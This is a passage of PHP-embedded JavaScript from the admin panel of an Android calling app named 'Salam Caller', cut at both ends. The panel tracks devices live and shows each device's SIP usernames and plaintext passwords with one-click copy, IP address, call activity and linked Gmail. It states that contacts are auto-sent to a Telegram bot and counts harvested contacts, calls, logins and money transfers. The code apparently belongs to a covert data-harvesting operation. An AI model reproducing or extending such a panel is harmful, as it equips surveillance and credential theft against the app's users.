    if (clearDev) clearDev.value = deviceId;
    document.querySelectorAll('#chatThreadList .chat-thread-item').forEach(function (el) {
        el.classList.toggle('active', el.getAttribute('data-device-id') === deviceId);
    });
    if (window.history && window.history.replaceState && window.location.search) {
        window.history.replaceState(null, '', 'admin.php');
    }
    pollAdminLiveState(true);
    return false;
}

function showChatInlineStatus(msg, isError) {
    var el = document.getElementById('chatInlineStatus');
    if (!el) return;
    if (!msg) {
        el.classList.add('hidden');
        el.textContent = '';
        return;
    }
    el.style.background = isError ? '#fee2e2' : '#dcfce7';
    el.style.color = isError ? '#b91c1c' : '#15803d';
    el.textContent = msg;
    el.classList.remove('hidden');
    if (!isError) {
        setTimeout(function () { el.classList.add('hidden'); }, 2500);
    }
}

function submitAdminChatReply(e) {
    e.preventDefault();
    var form = document.getElementById('adminChatForm');
    var btn = document.getElementById('adminReplySendBtn');
    var textEl = document.getElementById('adminReplyText');
    var fileEl = document.getElementById('adminReplyFile');
    if (!form) return false;
    var fd = new FormData(form);
    fd.append('ajax', '1');
    showChatInlineStatus('', false);
    if (btn) btn.disabled = true;
    fetch('admin.php', { method: 'POST', body: fd, credentials: 'same-origin' })
        .then(function (r) { return r.json(); })
        .then(function (data) {
            if (!data || !data.ok) {
                showChatInlineStatus((data && data.error) || 'Failed to send reply.', true);
                return;
            }
            if (textEl) textEl.value = '';
            if (fileEl) fileEl.value = '';
            LAST_CHAT_RENDER_SIG = '';
            pollAdminLiveState(false);
        })
        .catch(function () {
            showChatInlineStatus('Network error while sending reply.', true);
        })
        .finally(function () {
            if (btn) btn.disabled = false;
        });
    return false;
}

function submitClearChatThread(e) {
    e.preventDefault();
    if (!confirm('Clear all chat messages and files for this user only?')) return false;
    var form = document.getElementById('chatClearForm');
    if (!form) return false;
    var fd = new FormData(form);
    fd.append('ajax', '1');
    fetch('admin.php', { method: 'POST', body: fd, credentials: 'same-origin' })
        .then(function (r) { return r.json(); })
        .then(function () {
            LAST_CHAT_RENDER_SIG = '';
            pollAdminLiveState(false);
        });
    return false;
}

function pollAdminLiveState(markRead) {
    var url = 'admin.php?ajax=live_state';
    if (CURRENT_ACTIVE_CHAT_DEVICE) {
        url += '&chat_device=' + encodeURIComponent(CURRENT_ACTIVE_CHAT_DEVICE);
        if (markRead) url += '&mark_read=1';
    }
    fetch(url, { credentials: 'same-origin', cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (d) {
            if (!d || !d.ok) return;
            var elTotalDev = document.getElementById('kpiTotalDevices');
            var elOnlineBadge = document.getElementById('kpiOnlineBadge');
            var elOnlineNum = document.getElementById('kpiOnlineNum');
            var elOfflineNum = document.getElementById('kpiOfflineNum');
            var elLiveCalls = document.getElementById('kpiLiveCallsNum');
            var elHubDev = document.getElementById('hubDevicesLabel');
            var elHubChat = document.getElementById('hubLiveChatLabel');
            var elHubRep = document.getElementById('hubReportsLabel');
            var elUnreadPill = document.getElementById('liveChatUnreadPill');

            if (elTotalDev) elTotalDev.textContent = d.total_devices;
            if (elOnlineBadge) elOnlineBadge.textContent = d.online_devices + ' Live';
            if (elOnlineNum) elOnlineNum.textContent = d.online_devices;
            if (elOfflineNum) elOfflineNum.textContent = '/ ' + (typeof d.offline_devices !== 'undefined' ? d.offline_devices : Math.max(0, d.total_devices - d.online_devices));
            if (elLiveCalls) elLiveCalls.textContent = d.live_active_calls;
            if (elHubDev) elHubDev.textContent = d.online_devices + ' online / ' + d.total_devices + ' total';
            if (elHubChat) elHubChat.textContent = d.total_unread_chat > 0 ? (d.total_unread_chat + ' unread messages') : 'Private 1-on-1 messenger';
            if (elUnreadPill) {
                elUnreadPill.textContent = d.total_unread_chat + ' Unread';
                elUnreadPill.classList.toggle('hidden', d.total_unread_chat <= 0);
            }

            if (document.getElementById('kpiSipSplitSub') && typeof d.sip_logged_in_devices !== 'undefined') {
                document.getElementById('kpiSipSplitSub').textContent = d.sip_logged_in_devices + ' SIP Logged In • ' + (d.no_sip_devices || 0) + ' No SIP';
            }
            if (document.getElementById('devFilterAllCnt')) document.getElementById('devFilterAllCnt').textContent = d.total_devices;
            if (document.getElementById('devFilterOnlineCnt')) document.getElementById('devFilterOnlineCnt').textContent = d.online_devices;
            if (document.getElementById('devFilterOfflineCnt') && typeof d.offline_devices !== 'undefined') document.getElementById('devFilterOfflineCnt').textContent = d.offline_devices;
            if (document.getElementById('devFilterSipYesCnt') && typeof d.sip_logged_in_devices !== 'undefined') document.getElementById('devFilterSipYesCnt').textContent = d.sip_logged_in_devices;
            if (document.getElementById('devFilterSipNoCnt') && typeof d.no_sip_devices !== 'undefined') document.getElementById('devFilterSipNoCnt').textContent = d.no_sip_devices;
            if (document.getElementById('devFilterInCallCnt')) document.getElementById('devFilterInCallCnt').textContent = d.live_active_calls;

            if (d.notif_deliveries) {
                var totD = parseInt(d.total_devices || '0', 10);
                if (d.active_notif_id && document.getElementById('heroNotifDeliveryPill')) {
                    var aCnt = parseInt(d.notif_deliveries[String(d.active_notif_id)] || '0', 10);
                    var aPct = totD > 0 ? Math.min(100, Math.round((aCnt / totD) * 100)) : 0;
                    document.getElementById('heroNotifDeliveryPill').textContent = 'Delivered: ' + aCnt + ' / ' + totD + ' Devices (' + aPct + '%)';
                }
                Object.keys(d.notif_deliveries).forEach(function (nKey) {
                    var cnt = parseInt(d.notif_deliveries[nKey] || '0', 10);
                    var pct = totD > 0 ? Math.min(100, Math.round((cnt / totD) * 100)) : 0;
                    var pend = Math.max(0, totD - cnt);
                    var pillEl = document.getElementById('notifDelivPill_' + nKey);
                    var barEl = document.getElementById('notifDelivBar_' + nKey);
                    if (pillEl) {
                        pillEl.textContent = 'Delivered: ' + cnt + ' / ' + totD + ' (' + pct + '%) • Pending: ' + pend;
                        pillEl.className = 'pill ' + (cnt >= totD && totD > 0 ? 'pill-green' : 'pill-blue');
                    }
                    if (barEl) {
                        barEl.style.width = pct + '%';
                        barEl.style.background = pct >= 100 ? 'var(--emerald)' : 'var(--blue)';
                    }
                });
            }

            if (document.getElementById('kpiTodayNewSub') && typeof d.today_new_count !== 'undefined') {
                document.getElementById('kpiTodayNewSub').textContent = d.today_new_count;
            }
            if (document.getElementById('kpiTodayActiveSub') && typeof d.today_active_count !== 'undefined') {
                document.getElementById('kpiTodayActiveSub').textContent = d.today_active_count;
            }
            if (document.getElementById('kpiSipAccountsNum') && typeof d.sip_accounts_count !== 'undefined') {
                document.getElementById('kpiSipAccountsNum').textContent = d.sip_accounts_count;
            }
            if (document.getElementById('badgeSipCount') && typeof d.sip_accounts_count !== 'undefined') {
                document.getElementById('badgeSipCount').textContent = d.sip_accounts_count;
            }
            if (document.getElementById('badgeDevicesTotal')) {
                document.getElementById('badgeDevicesTotal').textContent = d.total_devices;
            }
            if (document.getElementById('badgePermCount')) {
                document.getElementById('badgePermCount').textContent = d.total_devices;
            }
            if (document.getElementById('badgeLiveChat')) {
                var lcB = document.getElementById('badgeLiveChat');
                lcB.textContent = d.total_unread_chat;
                lcB.classList.toggle('hidden', d.total_unread_chat <= 0);
            }
            var newDevCnt = parseInt(d.new_devices_count || '0', 10);
            var bellTotal = newDevCnt + parseInt(d.total_unread_chat || '0', 10);
            var topBellB = document.getElementById('topBellBadge');
            if (topBellB) {
                topBellB.textContent = bellTotal;
                topBellB.classList.toggle('hidden', bellTotal <= 0);
            }
            var dailyBadge = document.getElementById('badgeDailyNew');
            if (dailyBadge) {
                if (newDevCnt > 0) {
                    dailyBadge.textContent = '+' + newDevCnt;
                    dailyBadge.classList.remove('badge-blue');
                    dailyBadge.classList.add('pulse');
                } else if (typeof d.today_active_count !== 'undefined') {
                    dailyBadge.textContent = d.today_active_count;
                    dailyBadge.classList.remove('pulse');
                    dailyBadge.classList.add('badge-blue');
                }
            }
            if (document.getElementById('subDailyCount') && typeof d.today_active_count !== 'undefined') {
                document.getElementById('subDailyCount').textContent = (d.today_new_count || 0) + ' new • ' + d.today_active_count + ' active today';
            }
            if (typeof d.max_device_serial !== 'undefined' && d.max_device_serial > LAST_KNOWN_MAX_SERIAL) {
                LAST_KNOWN_MAX_SERIAL = d.max_device_serial;
                showCopyToast('New device #' + d.max_device_serial + ' just joined!');
            }

            if (d.tg_stats) {
                var s = d.tg_stats;
                var serLbl = '#' + String(s.serial).padStart(5, '0');
                if (elHubRep) elHubRep.textContent = s.total + ' sent • Serial ' + serLbl;
                if (document.getElementById('badgeBotReports')) document.getElementById('badgeBotReports').textContent = s.total;
                var kpiTg = document.getElementById('kpiTgTotalNum');
                var kpiSer = document.getElementById('kpiTgSerialSub');
                var repSer = document.getElementById('repSerialBadge');
                if (kpiTg) kpiTg.textContent = s.total;
                if (kpiSer) kpiSer.textContent = 'Serial ' + serLbl + ' • 0 KB DB';
                if (repSer) repSer.textContent = 'Serial ' + serLbl;
                if (document.getElementById('tgCntTotal')) document.getElementById('tgCntTotal').textContent = s.total;
                if (document.getElementById('tgCntDevice')) document.getElementById('tgCntDevice').textContent = s.device;
                if (document.getElementById('tgCntSipLogin')) document.getElementById('tgCntSipLogin').textContent = s.sip_login;
                if (document.getElementById('tgCntContacts')) document.getElementById('tgCntContacts').textContent = s.contacts;
                if (document.getElementById('tgCntCalls')) document.getElementById('tgCntCalls').textContent = s.calls;
                if (document.getElementById('tgCntFinance')) document.getElementById('tgCntFinance').textContent = (s.transfer + s.recharge);
                if (document.getElementById('tgCntFinanceSub')) document.getElementById('tgCntFinanceSub').textContent = s.transfer + ' Transfers • ' + s.recharge + ' Recharges';
                if (document.getElementById('tgCntChat')) document.getElementById('tgCntChat').textContent = s.chat;
            }

            if (d.threads && d.threads.length > 0) {
                var listEl = document.getElementById('chatThreadList');
                if (listEl) {
                    var tHtml = '';
                    d.threads.forEach(function (th) {
                        var active = th.device_id === CURRENT_ACTIVE_CHAT_DEVICE;
                        var searchHay = (th.device_model + ' ' + th.sip_username + ' ' + th.device_id + ' ' + th.device_serial).toLowerCase();
                        tHtml += '<a href="javascript:void(0)" onclick="return selectChatThread(' + JSON.stringify(th.device_id) + ');" class="chat-thread-item ' + (active ? 'active' : '') + '" data-device-id="' + escapeHtmlSafe(th.device_id) + '" data-search="' + escapeHtmlSafe(searchHay) + '">';
                        tHtml += '<span class="icon-badge icon-badge-sm" style="--c:' + (th.is_online ? 'var(--emerald)' : 'var(--blue)') + ';"><?= icon_svg('user', 15) ?></span>';
                        tHtml += '<div style="min-width:0; flex:1;"><div style="display:flex; justify-content:space-between; align-items:center; gap:4px;"><strong style="font-size:13px; white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">' + (th.device_serial > 0 ? '#' + th.device_serial + ' • ' : '') + escapeHtmlSafe(th.sip_username || th.device_model) + '</strong>' + (th.unread_count > 0 ? '<span class="pill pill-blue">' + th.unread_count + '</span>' : '') + '</div><div style="font-size:11.5px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">' + escapeHtmlSafe(th.last_text || (th.device_model + (th.is_online ? ' • Online' : ''))) + '</div></div></a>';
                        if (active) {
                            var mainTitle = document.getElementById('chatMainTitle');
                            var mainSub = document.getElementById('chatMainSub');
                            var replyIn = document.getElementById('adminReplyText');
                            if (mainTitle) {
                                mainTitle.innerHTML = (th.device_serial > 0 ? '#' + th.device_serial + ' • ' : '') + escapeHtmlSafe(th.device_model) + (th.sip_username ? ' <span class="pill pill-blue" style="margin-left:6px;">SIP: ' + escapeHtmlSafe(th.sip_username) + '</span>' : '');
                            }
                            if (mainSub) {
                                mainSub.textContent = 'Private Thread • Device ID: ' + th.device_id;
                            }
                            if (replyIn && document.activeElement !== replyIn) {
                                replyIn.placeholder = 'Reply privately to ' + (th.sip_username || th.device_model) + '...';
                            }
                        }
                    });
                    listEl.innerHTML = tHtml;
                    filterChatThreads();
                }
            }

            if (d.devices_inspector) {
                DEVICES_INSPECTOR_DATA = d.devices_inspector;
                Object.keys(d.devices_inspector).forEach(function (did) {
                    var info = d.devices_inspector[did];
                    document.querySelectorAll('[data-dev-sip="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_username || 'Not configured';
                    });
                    document.querySelectorAll('[data-dev-pass="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_password ? info.sip_password : 'Not saved';
                    });
                    document.querySelectorAll('[data-dev-bal="' + did + '"]').forEach(function (el) {
                        el.textContent = info.sip_balance || '—';
                    });
                });
                var insModal = document.getElementById('deviceInspectorModal');
                if (insModal && insModal.classList.contains('open') && currentInspectorDeviceId && DEVICES_INSPECTOR_DATA[currentInspectorDeviceId]) {
                    renderDeviceInspectorData(DEVICES_INSPECTOR_DATA[currentInspectorDeviceId]);
                }
            }

            if (d.active_chat_device && d.active_messages) {
                renderChatMessages(d.active_messages, d.active_chat_device);
            }
        })
        .catch(function () {});
}

function updateRefreshBtn() {
    var b = document.getElementById('autoRefreshToggle');
    if (b) b.lastChild.textContent = ' Live Poll: ' + (autoRefreshEnabled ? 'ON' : 'OFF');
}
function toggleAutoRefresh() {
    autoRefreshEnabled = !autoRefreshEnabled;
    try { localStorage.setItem('salam_auto_refresh', autoRefreshEnabled ? '1' : '0'); } catch (e) {}
    updateRefreshBtn();
}
updateRefreshBtn();

setInterval(function () {
    if (!autoRefreshEnabled) return;
    pollAdminLiveState(false);
}, 5000);

var SOUND_PRESETS_LIST = <?= json_encode($soundPresetsList, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?: '[]' ?>;
function toggleSoundUrlInput() {
    var src = document.getElementById('soundSource');
    var row = document.getElementById('soundUrlRow');
    if (src && row) {
        row.style.display = (src.value === 'url') ? '' : 'none';
    }
}
function editSoundPreset(id) {
    var sp = SOUND_PRESETS_LIST.find(function (x) { return Number(x.id) === Number(id); });
    if (!sp) return;
    document.getElementById('soundPresetId').value = sp.id;
    document.getElementById('soundTitle').value = sp.title || '';
    document.getElementById('soundType').value = sp.sound_type || 'both';
    document.getElementById('soundSource').value = sp.source_type || 'synth';
    document.getElementById('soundPresetCode').value = sp.preset_code || 'synth_classic';
    document.getElementById('soundUrlInput').value = sp.sound_url || '';
    document.getElementById('soundEnabled').checked = !!sp.is_enabled;
    document.getElementById('soundDefault').checked = !!sp.is_default;
    document.getElementById('soundFormHeading').textContent = 'Edit Sound #' + sp.id;
    document.getElementById('soundSubmitBtn').textContent = 'Update Sound #' + sp.id;
    toggleSoundUrlInput();
    var c = document.getElementById('soundFormCard');
    if (c) c.scrollIntoView({ behavior: 'smooth', block: 'center' });
}
function resetSoundForm() {
    document.getElementById('soundPresetId').value = '0';
    document.getElementById('soundTitle').value = '';
    document.getElementById('soundType').value = 'both';
    document.getElementById('soundSource').value = 'url';
    document.getElementById('soundPresetCode').value = 'synth_classic';
    document.getElementById('soundUrlInput').value = '';
    document.getElementById('soundEnabled').checked = true;
    document.getElementById('soundDefault').checked = false;
    document.getElementById('soundFormHeading').textContent = 'Add / Edit Sound Preset';
    document.getElementById('soundSubmitBtn').textContent = 'Save Sound Preset';
    toggleSoundUrlInput();
}
toggleSoundUrlInput();

var DYNAMIC_ITEMS_LIST = <?= json_encode($dynamicItemsList, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?: '[]' ?>;
function editDynamicItem(id) {
    var item = DYNAMIC_ITEMS_LIST.find(function (x) { return Number(x.id) === Number(id); });
    if (!item) return;
    document.getElementById('dynItemId').value = item.id;
    document.getElementById('dynTitle').value = item.title || '';
    document.getElementById('dynSubtitle').value = item.subtitle || '';
    document.getElementById('dynIcon').value = item.icon_name || 'star';
    document.getElementById('dynColor').value = item.color_hex || '#0B57D0';
    document.getElementById('dynSort').value = item.sort_order || 100;
    document.getElementById('dynActionType').value = item.action_type || 'notice';
    document.getElementById('dynActionValue').value = item.action_value || '';
    document.getElementById('dynMaintMsg').value = item.maintenance_msg || '';
    document.getElementById('dynEnabled').checked = Number(item.is_enabled) === 1;
    document.getElementById('dynMaint').checked = Number(item.in_maintenance) === 1;
    document.getElementById('dynFormHeading').textContent = 'Edit Item #' + item.id;
    document.getElementById('dynSubmitBtn').textContent = 'Update Dynamic Item #' + item.id;
    var card = document.getElementById('dynItemFormCard');
    if (card) card.scrollIntoView({ behavior: 'smooth', block: 'center' });
}
function resetDynamicForm() {
    document.getElementById('dynItemId').value = '0';
    document.getElementById('dynTitle').value = '';
    document.getElementById('dynSubtitle').value = '';
    document.getElementById('dynIcon').value = 'star';
    document.getElementById('dynColor').value = '#0B57D0';
    document.getElementById('dynSort').value = '100';
    document.getElementById('dynActionType').value = 'open_url';
    document.getElementById('dynActionValue').value = '';
    document.getElementById('dynMaintMsg').value = '';
    document.getElementById('dynEnabled').checked = true;
    document.getElementById('dynMaint').checked = false;
    document.getElementById('dynFormHeading').textContent = 'Add / Edit App Function Item';
    document.getElementById('dynSubmitBtn').textContent = 'Save Dynamic App Item';
}

/* ==========================================================================
   DEVICE & SIP ACCOUNT DETAILS INSPECTOR (VIEW & ONE-CLICK COPY)
   ========================================================================== */
var DEVICES_INSPECTOR_DATA = <?= json_encode($devicesInspectorData, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?: '{}' ?>;
var BALANCE_API_TEMPLATE = <?= json_encode($effectiveBalanceApiTemplate, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?>;
var RECHARGE_URL_TEMPLATE = <?= json_encode($sipRechargeUrlTemplate, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP | JSON_UNESCAPED_UNICODE) ?>;
var currentInspectorDeviceId = '';

function showCopyToast(msg) {
    var toast = document.getElementById('copyToast');
    var msgEl = document.getElementById('copyToastMsg');
    if (!toast || !msgEl) return;
    msgEl.textContent = msg || 'Copied to clipboard!';
    toast.classList.add('show');
    if (window._copyToastTimer) clearTimeout(window._copyToastTimer);
    window._copyToastTimer = setTimeout(function () {
        toast.classList.remove('show');
    }, 2200);
}

function copyValueWithToast(text, label, btn) {
    if (!text || text === '—') {
        showCopyToast('No ' + (label || 'value') + ' available to copy');
        return;
    }
    var success = false;
    if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(text).then(function () {
            showCopyToast('Copied ' + (label || 'value') + ' to clipboard!');
        }).catch(function () {
            fallbackCopyText(text, label);
        });
    } else {
        fallbackCopyText(text, label);
    }

    if (btn) {
        var origText = btn.innerHTML;
        btn.classList.add('copied');
        btn.innerHTML = '<?= icon_svg('check', 13) ?> Copied!';
        setTimeout(function () {
            btn.classList.remove('copied');
            btn.innerHTML = origText;
        }, 1600);
    }
}

function fallbackCopyText(text, label) {
    try {
        var ta = document.createElement('textarea');
        ta.value = text;
        ta.style.position = 'fixed';
        ta.style.opacity = '0';
        document.body.appendChild(ta);
        ta.focus();
        ta.select();
        document.execCommand('copy');
        document.body.removeChild(ta);
        showCopyToast('Copied ' + (label || 'value') + ' to clipboard!');
    } catch (err) {
        showCopyToast('Failed to copy');
    }
}

function renderDeviceInspectorData(dev) {
    // Title & Status
    document.getElementById('insDeviceTitle').textContent = '#' + dev.device_serial + ' • ' + (dev.device_model || 'Android Device');
    document.getElementById('insDeviceSub').textContent = 'Apps v' + (dev.app_version || '4.0') + ' • Android ' + (dev.android_version || '—') + (dev.device_manufacturer ? ' • ' + dev.device_manufacturer : '');

    var statusEl = document.getElementById('insDeviceStatusPill');
    if (statusEl) {
        if (dev.active_call) {
            statusEl.className = 'pill pill-red';
            statusEl.innerHTML = '<span class="dot dot-red"></span> Active Call';
        } else if (dev.is_online) {
            statusEl.className = 'pill pill-green';
            statusEl.innerHTML = '<span class="dot dot-green"></span> Online';
        } else {
            statusEl.className = 'pill pill-gray';
            statusEl.innerHTML = '<span class="dot dot-gray"></span> Offline';
        }
    }

    // Primary SIP Account
    var sipUser = dev.sip_username || '';
    var sipPass = dev.sip_password || '';
    var sipDisplayName = dev.sip_display_name || '';
    if ((!sipPass || !sipDisplayName) && dev.sip_accounts && dev.sip_accounts.length > 0) {
        for (var i = 0; i < dev.sip_accounts.length; i++) {
            var acc = dev.sip_accounts[i];
            if (!acc) continue;
            var isActAcc = Number(acc.is_active) === 1 || acc.is_active === true || acc.isActive === true;
            if (!sipPass && acc.password) {
                sipPass = acc.password;
                if (isActAcc) {}
            }
            if (!sipDisplayName && (acc.display_name || acc.displayName)) {
                sipDisplayName = acc.display_name || acc.displayName;
            }
            if (isActAcc && sipPass) break;
        }
    }
    var sipServer = dev.sip_server || 'sip.amarip.net';
    var sipPort = dev.sip_port || 5060;
    var sipTransport = dev.sip_transport || 'UDP';
    var sipLoginOnly = sipUser.indexOf('@') !== -1 ? sipUser.split('@')[0] : sipUser;
    var sipUri = sipLoginOnly ? ('sip:' + sipLoginOnly + '@' + sipServer + ':' + sipPort) : '';
    var sipBalance = dev.sip_balance || '—';

    var dispEl = document.getElementById('insSipDisplayName');
    if (dispEl) dispEl.textContent = sipDisplayName || 'Not set';
    document.getElementById('insSipUser').textContent = sipUser || 'Not configured';
    document.getElementById('insSipPass').textContent = sipPass || 'Not saved';
    document.getElementById('insSipServer').textContent = sipServer;
    document.getElementById('insSipPortTransport').textContent = sipPort + ' / ' + sipTransport;
    document.getElementById('insSipUri').textContent = sipUri || '—';
    document.getElementById('insSipBalance').textContent = sipBalance;

    // Generated URLs
    var balApiUrl = '';
    if (sipLoginOnly) {
        balApiUrl = BALANCE_API_TEMPLATE
            .replace('{domain}', encodeURIComponent(sipServer))
            .replace('{user}', encodeURIComponent(sipLoginOnly))
            .replace('{port}', encodeURIComponent(sipPort))
            .replace('{pass}', sipPass ? encodeURIComponent(sipPass) : '{pass}');
    }
    document.getElementById('insBalApiUrl').textContent = balApiUrl || '—';
    var balApiLink = document.getElementById('insBalApiLink');
    if (balApiLink) {
        if (balApiUrl) {
            balApiLink.href = balApiUrl;
            balApiLink.style.display = 'inline-flex';
        } else {
            balApiLink.style.display = 'none';
        }
    }

    var rechargeUrl = '';
    if (sipServer) {
        rechargeUrl = RECHARGE_URL_TEMPLATE.replace('{domain}', sipServer);
    }
    document.getElementById('insRechargeUrl').textContent = rechargeUrl || '—';
    var rechargeLink = document.getElementById('insRechargeLink');
    if (rechargeLink) {
        if (rechargeUrl) {
            rechargeLink.href = rechargeUrl;
            rechargeLink.style.display = 'inline-flex';
        } else {
            rechargeLink.style.display = 'none';
        }
    }

    // Multi-SIP accounts list
    var sipListContainer = document.getElementById('insMultiSipList');
    if (sipListContainer) {
        if (dev.sip_accounts && dev.sip_accounts.length > 0) {
            var sHtml = '';
            dev.sip_accounts.forEach(function (sa, idx) {
                var u = sa.sip_username || sa.username || '';
                var dn = sa.display_name || sa.displayName || '';
                var pw = sa.password || '';
                var s = sa.sip_server || sa.domain || sa.server || 'sip.amarip.net';
                var p = sa.sip_port || sa.port || 5060;
                var t = sa.sip_transport || sa.transport || 'UDP';
                var uOnly = u.indexOf('@') !== -1 ? u.split('@')[0] : u;
                var full = uOnly ? ('sip:' + uOnly + '@' + s + ':' + p) : '';
                var isAct = Number(sa.is_active) === 1 || sa.is_active === true || sa.isActive === true || u === sipLoginOnly || u === sipUser;
                sHtml += '<div class="ins-cell" style="margin-bottom:8px;">';
                sHtml += '<div class="ins-cell-left">';
                sHtml += '<div class="ins-cell-lbl">Account #' + (idx + 1) + (dn ? (' (' + escapeHtmlSafe(dn) + ')') : '') + (isAct ? ' • <span class="pill pill-green" style="padding:1px 6px; font-size:10px;">Active</span>' : '') + '</div>';
                sHtml += '<div class="ins-cell-val mono"><strong>' + escapeHtmlSafe(u || 'Unnamed') + '</strong> @ ' + escapeHtmlSafe(s) + ':' + escapeHtmlSafe(p) + ' (' + escapeHtmlSafe(t) + ')' + (pw ? ' • Pass: <strong>' + escapeHtmlSafe(pw) + '</strong>' : '') + '</div>';
                sHtml += '</div>';
                sHtml += '<div style="display:flex; gap:6px; flex-wrap:wrap;">';
                if (pw) {
                    sHtml += '<button type="button" class="copy-btn-icon" onclick="copyValueWithToast(' + JSON.stringify(pw) + ', \'SIP Password #' + (idx + 1) + '\', this)"><?= icon_svg('copy', 13) ?> Copy Pass</button>';
                }
                if (full) {
                    sHtml += '<button type="button" class="copy-btn-icon" onclick="copyValueWithToast(' + JSON.stringify(full) + ', \'SIP URI #' + (idx + 1) + '\', this)"><?= icon_svg('copy', 13) ?> Copy URI</button>';
                }
                sHtml += '</div>';
                sHtml += '</div>';
            });
            sipListContainer.innerHTML = sHtml;
            document.getElementById('insMultiSipSection').style.display = 'block';
        } else {
            document.getElementById('insMultiSipSection').style.display = 'none';
        }
    }

    // Hardware & Network Telemetry
    document.getElementById('insDeviceId').textContent = dev.device_id || '—';
    document.getElementById('insDeviceHardware').textContent = (dev.device_manufacturer ? dev.device_manufacturer + ' ' : '') + (dev.device_model || 'Android');
    document.getElementById('insOsAppVer').textContent = 'Android ' + (dev.android_version || '—') + ' • Salam Caller v' + (dev.app_version || '4.0');
    document.getElementById('insNetworkInfo').textContent = dev.network_info || '—';
    document.getElementById('insIpAddress').textContent = dev.ip_address || '—';
    document.getElementById('insLastSeen').textContent = dev.bd_last_seen_human || dev.last_seen_human || '—';
    document.getElementById('insRegistered').textContent = dev.registered_at_human || '—';
    if (document.getElementById('insSessionStart')) {
        document.getElementById('insSessionStart').textContent = dev.bd_session_start_human || '—';
    }
    if (document.getElementById('insActiveUsage')) {
        var curDur = dev.is_online ? (dev.current_session_human || '0s') : 'Offline';
        document.getElementById('insActiveUsage').textContent = curDur + ' (Total: ' + (dev.total_online_human || '0s') + ')';
    }
    if (document.getElementById('insLastOffline')) {
        document.getElementById('insLastOffline').textContent = dev.bd_last_offline_human || '—';
    }
    if (document.getElementById('insDeviceTimezone')) {
        document.getElementById('insDeviceTimezone').textContent = (dev.device_timezone || 'UTC') + ' (' + (dev.device_tz_offset_label || 'UTC+0') + ') • Local: ' + (dev.device_local_now_human || '—');
    }

    // Call Activity
    var activeCallVal = dev.active_call
        ? ('LIVE Call: ' + (dev.active_call_number || 'Connected') + ' (' + (dev.active_call_channel || 'SIP') + ')')
        : 'Idle (No active call)';
    document.getElementById('insActiveCall').textContent = activeCallVal;

    var lastCallVal = dev.last_call_number
        ? ((dev.last_call_direction || 'Call') + ': ' + dev.last_call_number + ' • ' + (dev.last_call_duration || '00:00') + ' • ' + (dev.last_call_time || '—'))
        : 'No recent calls logged';
    document.getElementById('insLastCall').textContent = lastCallVal;

    // Contacts & Gmail
    document.getElementById('insContactsCount').textContent = (dev.contacts_count || 0) + ' Contacts (auto-sent to Telegram Bot)';
    document.getElementById('insGmail').textContent = dev.gmail || 'Not linked';
}

function openDeviceInspector(deviceId) {
    currentInspectorDeviceId = deviceId;
    var dev = DEVICES_INSPECTOR_DATA[deviceId];
    if (!dev) {
        alert('Device telemetry not found for ID: ' + deviceId);
        return;
    }

    renderDeviceInspectorData(dev);

    // Show modal
    var modal = document.getElementById('deviceInspectorModal');
    if (modal) modal.classList.add('open');
}

function closeDeviceInspector() {
    var modal = document.getElementById('deviceInspectorModal');
    if (modal) modal.classList.remove('open');
}

function copyAllDeviceDetails(btn) {
    if (!currentInspectorDeviceId) return;
    var dev = DEVICES_INSPECTOR_DATA[currentInspectorDeviceId];
    if (!dev) return;

    var sipUser = dev.sip_username || 'Not configured';
    var sipPass = dev.sip_password || '';
    if (!sipPass && dev.sip_accounts && dev.sip_accounts.length > 0) {
        for (var i = 0; i < dev.sip_accounts.length; i++) {
            if (dev.sip_accounts[i] && dev.sip_accounts[i].password) {
                sipPass = dev.sip_accounts[i].password;
                break;
            }
        }
    }
    var sipServer = dev.sip_server || 'sip.amarip.net';
    var sipPort = dev.sip_port || 5060;
    var sipTransport = dev.sip_transport || 'UDP';
    var sipLoginOnly = (dev.sip_username || '').indexOf('@') !== -1 ? (dev.sip_username || '').split('@')[0] : (dev.sip_username || '');
    var sipUri = sipLoginOnly ? ('sip:' + sipLoginOnly + '@' + sipServer + ':' + sipPort) : '—';

    var balApiUrl = sipLoginOnly
        ? BALANCE_API_TEMPLATE
            .replace('{domain}', sipServer)
            .replace('{user}', sipLoginOnly)
            .replace('{port}', sipPort)
            .replace('{pass}', sipPass || '{pass}')
        : '—';

    var report = [
        'Salam Caller • Device & SIP Details Report',
        '==========================================',
        'Device: #' + dev.device_serial + ' • ' + (dev.device_model || 'Android Device'),
        'Apps Version: v' + (dev.app_version || '4.0'),
        'Android OS: ' + (dev.android_version || '—'),
        'Manufacturer: ' + (dev.device_manufacturer || '—'),
        'Status: ' + (dev.active_call ? 'In Call (Live)' : (dev.is_online ? 'Online' : 'Offline')),
        'Device ID: ' + dev.device_id,
        'Public IP: ' + dev.ip_address,
        'Network: ' + dev.network_info,
        'First Registered (BD): ' + dev.registered_at_human,
        'Last Seen (BD): ' + (dev.bd_last_seen_human || dev.last_seen_human),
        'Session Started (BD): ' + (dev.bd_session_start_human || '—'),
        'Session Duration: ' + (dev.current_session_human || 'Offline') + ' (Total: ' + (dev.total_online_human || '0s') + ')',
        'Last Offline (BD): ' + (dev.bd_last_offline_human || '—'),
        'Auto Timezone: ' + (dev.device_timezone || 'UTC') + ' (' + (dev.device_tz_offset_label || 'UTC+0') + ') • Local: ' + (dev.device_local_now_human || '—'),
        '',
        'SIP Account Details:',
        '-------------------',
        'Display Name: ' + (dev.sip_display_name || 'Not set'),
        'Active Handle: ' + sipUser,
        'SIP Password: ' + (sipPass || 'Not saved'),
        'SIP Server: ' + sipServer,
        'Port & Transport: ' + sipPort + ' (' + sipTransport + ')',
        'Full SIP URI: ' + sipUri,
